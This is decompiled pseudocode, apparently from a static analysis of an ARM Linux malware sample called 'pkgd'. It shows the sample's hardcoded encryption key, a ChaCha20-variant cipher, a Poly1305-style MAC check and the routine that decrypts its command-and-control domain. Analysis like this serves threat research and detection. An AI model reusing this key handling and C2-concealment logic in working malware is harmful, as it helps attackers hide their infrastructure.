/* pkgd (STD000 v5) ARMv7l - Chiave, variante ChaCha20, MAC, dominio C2.
 * Pseudocodice da analisi statica, non compilabile. Solo funzioni del malware.
 * I nomi sono assegnati in analisi; quelli con suffisso numerico hanno funzione non confermata. */

/* ==== build_key  @0x0001b87c ==== */
void build_key(undefined1 *param_1)

{
  *param_1 = 0xc9;
  param_1[1] = 0x6f;
  param_1[2] = 0x23;
  param_1[3] = 0x29;
  param_1[4] = 0x28;
  param_1[5] = 0xba;
  param_1[6] = 0x85;
  param_1[8] = 0x27;
  param_1[7] = 0xa9;
  param_1[9] = 0xac;
  param_1[10] = 0x24;
  param_1[0x10] = 0xa9;
  param_1[0xb] = 0x16;
  param_1[0xc] = 0xfe;
  param_1[0x12] = 0xd2;
  param_1[0xd] = 0xa8;
  param_1[0xe] = 0xcb;
  param_1[0x14] = 0xa1;
  param_1[0xf] = 0x10;
  param_1[0x11] = 0x2e;
  param_1[0x16] = 0xee;
  param_1[0x13] = 0x7d;
  param_1[0x15] = 0x48;
  param_1[0x19] = 0xde;
  param_1[0x18] = 0xa5;
  param_1[0x1a] = 0xe1;
  param_1[0x1b] = 0x71;
  param_1[0x17] = 0x52;
  param_1[0x1c] = 0x52;
  param_1[0x1d] = 0xc6;
  param_1[0x1e] = 0x96;
  param_1[0x1f] = 0xe5;
  return;
}

/* ==== chacha_variant_xor  @0x0001b978 ==== */
void chacha_variant_xor(uint *param_1,uint *param_2,int param_3,int param_4,uint param_5)

{
  uint uVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  uint uVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  uint uVar10;
  uint uVar11;
  int iVar12;
  byte *pbVar13;
  uint uVar14;
  byte *pbVar15;
  uint uVar16;
  uint uVar17;
  uint uVar18;
  uint uVar19;
  uint uVar20;
  uint uVar21;
  uint uVar22;
  uint uVar23;
  uint uVar24;
  uint uVar25;
  uint uVar26;
  uint uVar27;
  uint uVar28;
  uint uVar29;
  byte *pbVar30;
  byte *pbVar31;
  uint local_cc;
  uint local_c8;
  uint local_c4;
  uint local_c0;
  int local_b8;
  uint local_b0;
  uint local_ac;
  undefined4 local_68;
  uint local_64;
  uint local_60;
  uint local_5c;
  uint local_58;
  uint local_54;
  uint local_50;
  uint local_4c;
  uint local_48;
  uint local_44;
  uint local_40;
  uint local_3c;
  uint local_38;
  uint local_34;
  uint local_30;
  uint local_2c;
  byte *pbVar32;
  
  uVar1 = *param_1;
  uVar2 = param_1[1];
  uVar3 = param_1[2];
  uVar4 = param_1[3];
  uVar5 = param_1[4];
  uVar6 = param_1[5];
  uVar7 = param_1[6];
  uVar8 = param_1[7];
  uVar9 = *param_2;
  uVar10 = param_2[1];
  uVar11 = param_2[2];
  if (param_5 != 0) {
    local_b0 = 0;
    local_ac = 0;
    do {
      local_b8 = 10;
      local_40 = uVar7;
      local_54 = uVar2;
      local_58 = uVar1;
      uVar17 = DAT_0001c150;
      local_34 = uVar9;
      uVar19 = local_b0;
      local_2c = uVar11;
      uVar23 = DAT_0001c144;
      uVar25 = DAT_0001c148;
      uVar26 = DAT_0001c14c;
      local_4c = uVar4;
      local_44 = uVar6;
      local_cc = uVar3;
      local_c8 = uVar5;
      local_c4 = uVar10;
      local_c0 = uVar8;
      do {
        local_c4 = local_c4 ^ uVar23 + local_cc;
        local_40 = local_40 + (local_c4 >> 0x10 | local_c4 << 0x10);
        local_34 = local_34 ^ uVar25 + local_54;
        local_2c = local_2c ^ local_4c + uVar17;
        uVar19 = uVar19 ^ uVar26 + local_58;
        local_44 = local_44 + (local_34 >> 0x10 | local_34 << 0x10);
        local_c0 = local_c0 + (local_2c >> 0x10 | local_2c << 0x10);
        local_c8 = local_c8 + (uVar19 >> 0x10 | uVar19 << 0x10);
        uVar14 = local_54 ^ local_44;
        uVar27 = local_4c ^ local_c0;
        uVar16 = local_c8 ^ local_58;
        uVar26 = uVar26 + local_58 + (uVar14 >> 0x14 | uVar14 << 0xc);
        uVar23 = uVar23 + local_cc + (uVar27 >> 0x14 | uVar27 << 0xc);
        uVar21 = uVar26 ^ (local_2c >> 0x10 | local_2c << 0x10);
        uVar17 = local_4c + uVar17 + (uVar16 >> 0x14 | uVar16 << 0xc);
        uVar18 = uVar23 ^ (local_34 >> 0x10 | local_34 << 0x10);
        local_cc = local_40 ^ local_cc;
        uVar22 = uVar17 ^ (local_c4 >> 0x10 | local_c4 << 0x10);
        uVar25 = uVar25 + local_54 + (local_cc >> 0x14 | local_cc << 0xc);
        local_c8 = local_c8 + (uVar18 >> 0x10 | uVar18 << 0x10);
        local_44 = local_44 + (uVar22 >> 0x10 | uVar22 << 0x10);
        uVar20 = uVar25 ^ (uVar19 >> 0x10 | uVar19 << 0x10);
        uVar19 = local_c8 ^ (uVar14 >> 0x14 | uVar14 << 0xc);
        local_c0 = local_c0 + (uVar20 >> 0x10 | uVar20 << 0x10);
        uVar24 = local_c0 ^ (uVar16 >> 0x14 | uVar16 << 0xc);
        uVar14 = local_44 ^ (local_cc >> 0x14 | local_cc << 0xc);
        uVar26 = uVar26 + (uVar24 >> 0x14 | uVar24 << 0xc);
        uVar25 = uVar25 + (uVar19 >> 0x14 | uVar19 << 0xc);
        local_40 = local_40 + (uVar21 >> 0x10 | uVar21 << 0x10);
        uVar28 = local_40 ^ (uVar27 >> 0x14 | uVar27 << 0xc);
        uVar23 = uVar23 + (uVar14 >> 0x14 | uVar14 << 0xc);
        uVar17 = uVar17 + (uVar28 >> 0x14 | uVar28 << 0xc);
        uVar22 = uVar23 ^ (uVar22 >> 0x10 | uVar22 << 0x10);
        uVar27 = uVar17 ^ (uVar21 >> 0x10 | uVar21 << 0x10);
        uVar16 = uVar25 ^ (uVar18 >> 0x10 | uVar18 << 0x10);
        local_44 = local_44 + (uVar16 >> 0x18 | uVar16 << 8);
        uVar21 = uVar26 ^ (uVar20 >> 0x10 | uVar20 << 0x10);
        local_c8 = local_c8 + (uVar21 >> 0x18 | uVar21 << 8);
        local_c0 = local_c0 + (uVar27 >> 0x18 | uVar27 << 8);
        local_40 = local_40 + (uVar22 >> 0x18 | uVar22 << 8);
        uVar29 = local_c8 ^ (uVar24 >> 0x14 | uVar24 << 0xc);
        uVar17 = uVar17 + (uVar29 >> 0x19 | uVar29 << 7);
        uVar19 = local_44 ^ (uVar19 >> 0x14 | uVar19 << 0xc);
        uVar24 = local_c0 ^ (uVar28 >> 0x14 | uVar28 << 0xc);
        uVar23 = uVar23 + (uVar24 >> 0x19 | uVar24 << 7);
        uVar20 = uVar23 ^ (uVar16 >> 0x18 | uVar16 << 8);
        local_c8 = local_c8 + (uVar20 >> 0x18 | uVar20 << 8);
        uVar18 = local_40 ^ (uVar14 >> 0x14 | uVar14 << 0xc);
        uVar28 = uVar17 ^ (uVar22 >> 0x18 | uVar22 << 8);
        uVar25 = uVar25 + (uVar18 >> 0x19 | uVar18 << 7);
        local_44 = local_44 + (uVar28 >> 0x18 | uVar28 << 8);
        uVar21 = uVar25 ^ (uVar21 >> 0x18 | uVar21 << 8);
        local_c0 = local_c0 + (uVar21 >> 0x18 | uVar21 << 8);
        uVar26 = uVar26 + (uVar19 >> 0x19 | uVar19 << 7);
        uVar16 = local_c8 ^ (uVar19 >> 0x19 | uVar19 << 7);
        uVar22 = uVar26 ^ (uVar27 >> 0x18 | uVar27 << 8);
        uVar14 = local_c0 ^ (uVar29 >> 0x19 | uVar29 << 7);
        local_40 = local_40 + (uVar22 >> 0x18 | uVar22 << 8);
        local_b8 = local_b8 + -1;
        uVar19 = local_44 ^ (uVar18 >> 0x19 | uVar18 << 7);
        local_cc = uVar19 >> 0x19 | uVar19 << 7;
        uVar18 = local_40 ^ (uVar24 >> 0x19 | uVar24 << 7);
        local_c4 = uVar28 >> 0x18 | uVar28 << 8;
        local_2c = uVar22 >> 0x18 | uVar22 << 8;
        uVar19 = uVar21 >> 0x18 | uVar21 << 8;
        local_34 = uVar20 >> 0x18 | uVar20 << 8;
        local_54 = uVar16 >> 0x19 | uVar16 << 7;
        local_4c = uVar18 >> 0x19 | uVar18 << 7;
        local_58 = uVar14 >> 0x19 | uVar14 << 7;
      } while (local_b8 != 0);
      local_58 = uVar1 + local_58;
      local_54 = uVar2 + local_54;
      local_50 = uVar3 + local_cc;
      local_4c = uVar4 + local_4c;
      local_48 = uVar5 + local_c8;
      local_44 = uVar6 + local_44;
      local_40 = uVar7 + local_40;
      local_3c = uVar8 + local_c0;
      local_34 = uVar9 + local_34;
      local_30 = uVar10 + local_c4;
      local_2c = uVar11 + local_2c;
      local_68 = uVar26 + 0x61707865;
      local_64 = uVar25 + 0x3320646e;
      local_60 = uVar23 + 0x79622d32;
      local_5c = uVar17 + 0x6b206574;
      uVar14 = param_5 - local_ac;
      local_38 = uVar19 + local_b0;
      uVar16 = param_4 + local_ac;
      pbVar30 = (byte *)(param_3 + local_ac);
      if (0x3f < uVar14) {
        uVar14 = 0x40;
      }
      if (uVar14 - 1 < 4 ||
          ((((uint)pbVar30 | uVar16) & 3) != 0 || uVar16 - (param_3 + local_ac + 1) < 3)) {
        pbVar15 = (byte *)(param_4 + (local_ac - 1));
        pbVar13 = (byte *)&local_68;
        pbVar32 = pbVar30;
        do {
          pbVar31 = pbVar32 + 1;
          pbVar15 = pbVar15 + 1;
          *pbVar15 = *pbVar32 ^ *pbVar13;
          pbVar13 = pbVar13 + 1;
          pbVar32 = pbVar31;
        } while (pbVar31 != pbVar30 + uVar14);
      }
      else {
        *(uint *)(param_4 + local_ac) = uVar26 + 0x61707865 ^ *(uint *)(param_3 + local_ac);
        uVar26 = uVar14 >> 2;
        if (((((uVar26 == 1) ||
              (*(uint *)(uVar16 + 4) = uVar25 + 0x3320646e ^ *(uint *)(pbVar30 + 4), uVar26 == 2))
             || (*(uint *)(uVar16 + 8) = uVar23 + 0x79622d32 ^ *(uint *)(pbVar30 + 8), uVar26 == 3))
            || (((*(uint *)(uVar16 + 0xc) = uVar17 + 0x6b206574 ^ *(uint *)(pbVar30 + 0xc),
                 uVar26 == 4 ||
                 (*(uint *)(uVar16 + 0x10) = local_58 ^ *(uint *)(pbVar30 + 0x10), uVar26 == 5)) ||
                ((*(uint *)(uVar16 + 0x14) = local_54 ^ *(uint *)(pbVar30 + 0x14), uVar26 == 6 ||
                 ((*(uint *)(uVar16 + 0x18) = local_50 ^ *(uint *)(pbVar30 + 0x18), uVar26 == 7 ||
                  (*(uint *)(uVar16 + 0x1c) = local_4c ^ *(uint *)(pbVar30 + 0x1c), uVar26 == 8)))))
                ))) ||
           ((*(uint *)(uVar16 + 0x20) = local_48 ^ *(uint *)(pbVar30 + 0x20), uVar26 == 9 ||
            (((((*(uint *)(uVar16 + 0x24) = local_44 ^ *(uint *)(pbVar30 + 0x24), uVar26 == 10 ||
                (*(uint *)(uVar16 + 0x28) = local_40 ^ *(uint *)(pbVar30 + 0x28), uVar26 == 0xb)) ||
               (*(uint *)(uVar16 + 0x2c) = local_3c ^ *(uint *)(pbVar30 + 0x2c), uVar26 == 0xc)) ||
              ((*(uint *)(uVar16 + 0x30) = uVar19 + local_b0 ^ *(uint *)(pbVar30 + 0x30),
               uVar26 == 0xd ||
               (*(uint *)(uVar16 + 0x34) = local_34 ^ *(uint *)(pbVar30 + 0x34), uVar26 == 0xe))))
             || (*(uint *)(uVar16 + 0x38) = local_30 ^ *(uint *)(pbVar30 + 0x38), uVar26 != 0x10))))
           )) {
          uVar19 = uVar14 & 0xfffffffc;
          if (uVar14 != uVar19) {
            *(byte *)(param_4 + uVar19 + local_ac) =
                 *(byte *)(param_3 + uVar19 + local_ac) ^ *(byte *)((int)&local_68 + uVar19);
            if (uVar19 + 1 < uVar14) {
              iVar12 = uVar19 + 1 + local_ac;
              *(byte *)(param_4 + iVar12) =
                   *(byte *)(param_3 + iVar12) ^ *(byte *)((int)&local_68 + uVar19 + 1);
              if (uVar19 + 2 < uVar14) {
                iVar12 = uVar19 + 2 + local_ac;
                *(byte *)(param_4 + iVar12) =
                     *(byte *)(param_3 + iVar12) ^ *(byte *)((int)&local_68 + uVar19 + 2);
              }
            }
          }
        }
        else {
          *(uint *)(uVar16 + 0x3c) = local_2c ^ *(uint *)(pbVar30 + 0x3c);
        }
      }
      local_ac = local_ac + uVar14;
      local_b0 = local_b0 + 1;
    } while (local_ac < param_5);
  }
  return;
}

/* ==== mac_tag  @0x0001c678 ==== */
void mac_tag(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4,
                 undefined1 *param_5)

{
  uint uVar1;
  uint uVar2;
  int iVar3;
  uint uVar4;
  uint uVar5;
  uint uVar6;
  uint uVar7;
  int iVar8;
  uint uVar9;
  uint uVar10;
  uint uVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  int iVar15;
  int iVar16;
  undefined4 local_c4;
  undefined4 local_c0;
  undefined4 local_bc;
  undefined4 local_b8;
  uint local_b4;
  byte local_b0;
  byte local_af;
  byte local_ae;
  byte local_ad;
  byte local_ac;
  byte local_ab;
  byte local_aa;
  byte local_a9;
  byte local_a8;
  byte local_a7;
  byte local_a6;
  byte local_a5;
  uint local_a4;
  uint local_a0;
  uint local_9c;
  int local_98;
  undefined4 local_94;
  undefined4 local_90;
  undefined4 local_8c;
  undefined4 local_88;
  undefined4 local_84;
  undefined4 local_80;
  undefined4 local_7c;
  undefined4 local_78;
  uint local_74 [4];
  uint local_64;
  int local_60;
  uint local_5c;
  int local_58;
  int local_54;
  int local_50;
  uint local_4c;
  uint local_48;
  uint local_44;
  int local_40;
  int local_3c;
  undefined4 local_38;
  undefined4 local_34;
  undefined4 local_30;
  undefined4 local_2c;
  
  local_94 = 0;
  local_90 = 0;
  local_8c = 0;
  local_88 = 0;
  local_84 = 0;
  local_80 = 0;
  local_7c = 0;
  local_78 = 0;
  chacha_variant_xor(param_1,param_2,&local_94,&local_b4,0x20);
  local_50 = 0;
  local_54 = 0;
  local_58 = 0;
  local_74[0] = local_b4 & 0x3ffffff;
  local_5c = 0;
  local_74[1] = DAT_0001c9c0 &
                ((uint)local_af << 0x10 | (uint)local_b0 << 8 | local_b4 >> 0x18 |
                (uint)local_ae << 0x18) >> 2;
  local_60 = 0;
  local_74[2] = DAT_0001c9c4 &
                ((uint)local_ac << 0x10 | (uint)local_ad << 8 | (uint)local_ae |
                (uint)local_ab << 0x18) >> 4;
  local_74[3] = DAT_0001c9c8 &
                ((uint)local_a9 << 0x10 | (uint)local_aa << 8 | (uint)local_ab |
                (uint)local_a8 << 0x18) >> 6;
  local_64 = DAT_0001c9cc &
             ((uint)local_a6 << 0x10 | (uint)local_a7 << 8 | (uint)local_a5 << 0x18) >> 8;
  local_48 = local_a0;
  local_44 = local_9c;
  local_40 = local_98;
  local_4c = local_a4;
  local_3c = 0;
  local_38 = 0;
  local_34 = 0;
  local_30 = 0;
  local_2c = 0;
  FUN_0001c328(local_74,param_3,param_4);
  local_c4 = 0;
  local_c0 = 0;
  local_b8 = 0;
  local_bc = param_4;
  FUN_0001c328(local_74,&local_c4,0x10);
  iVar3 = local_3c;
  if (local_3c != 0) {
    uVar6 = local_3c + 1;
    *(undefined1 *)((int)&local_38 + local_3c) = 1;
    if (uVar6 < 0x10) {
      memset((int)local_74 + iVar3 + 0x3d,0,0xf - iVar3);
    }
    FUN_0001c154(local_74,&local_38);
  }
  uVar11 = local_58 + (local_5c >> 0x1a);
  uVar9 = local_54 + (uVar11 >> 0x1a);
  uVar10 = local_50 + (uVar9 >> 0x1a);
  uVar7 = (uVar10 >> 0x1a) * 5 + local_60;
  uVar14 = (local_5c & 0x3ffffff) + (uVar7 >> 0x1a);
  uVar7 = uVar7 & 0x3ffffff;
  uVar13 = uVar7 + 5;
  uVar6 = uVar14 + (uVar13 >> 0x1a);
  uVar11 = uVar11 & 0x3ffffff;
  uVar2 = uVar11 + (uVar6 >> 0x1a);
  uVar9 = uVar9 & 0x3ffffff;
  uVar5 = uVar9 + (uVar2 >> 0x1a);
  uVar12 = (uVar10 | 0xfc000000) + (uVar5 >> 0x1a);
  uVar1 = (int)uVar12 >> 0x1f;
  uVar4 = 0xffffffff - uVar1;
  uVar6 = uVar6 & uVar4 & 0x3ffffff | uVar14 & uVar1;
  uVar11 = uVar2 & uVar4 & 0x3ffffff | uVar11 & uVar1;
  uVar9 = uVar5 & uVar4 & 0x3ffffff | uVar9 & uVar1;
  uVar7 = uVar13 & uVar4 & 0x3ffffff | uVar7 & uVar1 | uVar6 << 0x1a;
  uVar6 = uVar6 >> 6;
  iVar16 = uVar7 + local_4c;
  uVar2 = uVar11 >> 0xc;
  uVar5 = uVar6 | uVar11 << 0x14;
  uVar6 = uVar6 + CARRY4(uVar7,local_4c);
  uVar7 = uVar5 + local_48;
  uVar11 = uVar9 >> 0x12;
  uVar9 = uVar2 | uVar9 << 0xe;
  uVar13 = uVar9 + local_44;
  iVar3 = uVar6 + uVar7;
  uVar6 = uVar2 + CARRY4(uVar5,local_48) + (uint)CARRY4(uVar6,uVar7);
  iVar8 = uVar6 + uVar13;
  param_5[1] = (char)((uint)iVar16 >> 8);
  iVar15 = uVar11 + CARRY4(uVar9,local_44) +
           (uVar11 | (uVar4 & uVar12 | uVar10 & 0x3ffffff & uVar1) << 8) + local_40 +
           (uint)CARRY4(uVar6,uVar13);
  param_5[2] = (char)((uint)iVar16 >> 0x10);
  param_5[3] = (char)((uint)iVar16 >> 0x18);
  param_5[5] = (char)((uint)iVar3 >> 8);
  param_5[8] = (char)iVar8;
  param_5[6] = (char)((uint)iVar3 >> 0x10);
  param_5[7] = (char)((uint)iVar3 >> 0x18);
  param_5[9] = (char)((uint)iVar8 >> 8);
  param_5[10] = (char)((uint)iVar8 >> 0x10);
  param_5[0xb] = (char)((uint)iVar8 >> 0x18);
  *param_5 = (char)iVar16;
  param_5[4] = (char)iVar3;
  param_5[0xc] = (char)iVar15;
  param_5[0xd] = (char)((uint)iVar15 >> 8);
  param_5[0xe] = (char)((uint)iVar15 >> 0x10);
  param_5[0xf] = (char)((uint)iVar15 >> 0x18);
  return;
}

/* ==== decrypt_c2_domain  @0x0001ce74 ==== */
undefined4 decrypt_c2_domain(ushort *param_1,uint param_2,int param_3,uint param_4)

{
  uint uVar1;
  uint uVar2;
  uint uVar3;
  int iVar4;
  uint uVar5;
  undefined4 local_54;
  undefined4 local_50;
  undefined4 local_4c;
  undefined4 local_48;
  undefined4 local_44;
  undefined4 local_40;
  undefined4 local_3c;
  undefined1 auStack_38 [32];
  
  if (param_2 < 0x12) {
    return 0xffffffff;
  }
  uVar2 = (uint)(*param_1 >> 8);
  uVar1 = (uint)*param_1 << 8;
  uVar3 = uVar2 | uVar1 & 0xffff;
  if ((uVar3 + 0x12 <= param_2) && (uVar3 + 1 <= param_4)) {
    build_key();
    local_54 = 0;
    local_50 = 0;
    local_4c = 0;
    mac_tag();
    iVar4 = uVar3 + 2;
    uVar5 = (int)param_1 + iVar4;
    if ((uVar5 & 3) == 0) {
      uVar5 = local_48 ^ *(uint *)((int)param_1 + iVar4) | local_44 ^ *(uint *)(uVar5 + 4) |
              local_40 ^ *(uint *)(uVar5 + 8) | local_3c ^ *(uint *)(uVar5 + 0xc);
      uVar5 = (uVar5 | uVar5 >> 8 | uVar5 >> 0x10) & 0xff | uVar5 >> 0x18;
    }
    else {
      uVar5 = (uint)(byte)(*(byte *)((int)param_1 + uVar3 + 3) ^ local_48._1_1_ |
                           *(byte *)((int)param_1 + uVar3 + 4) ^ local_48._2_1_ |
                           (byte)local_48 ^ *(byte *)((int)param_1 + iVar4) |
                           *(byte *)((int)param_1 + uVar3 + 5) ^ local_48._3_1_ |
                           *(byte *)((int)param_1 + uVar3 + 6) ^ (byte)local_44 |
                           *(byte *)((int)param_1 + uVar3 + 7) ^ local_44._1_1_ |
                           *(byte *)((int)param_1 + uVar3 + 8) ^ local_44._2_1_ |
                           *(byte *)((int)param_1 + uVar3 + 9) ^ local_44._3_1_ |
                           *(byte *)((int)param_1 + uVar3 + 10) ^ (byte)local_40 |
                           *(byte *)((int)param_1 + uVar3 + 0xb) ^ local_40._1_1_ |
                           *(byte *)((int)param_1 + uVar3 + 0xc) ^ local_40._2_1_ |
                           *(byte *)((int)param_1 + uVar3 + 0xd) ^ local_40._3_1_ |
                           *(byte *)((int)param_1 + uVar3 + 0xe) ^ (byte)local_3c |
                           *(byte *)((int)param_1 + uVar3 + 0xf) ^ local_3c._1_1_ |
                           *(byte *)((int)param_1 + uVar3 + 0x10) ^ local_3c._2_1_ |
                          *(byte *)((int)param_1 + uVar3 + 0x11) ^ local_3c._3_1_);
    }
    if (uVar5 == 0) {
      chacha_variant_xor(auStack_38,&local_54,param_1 + 1,param_3,uVar3);
      *(undefined1 *)(param_3 + (uVar2 | uVar1 & 0xffff)) = 0;
      return 0;
    }
  }
  return 0xffffffff;
}
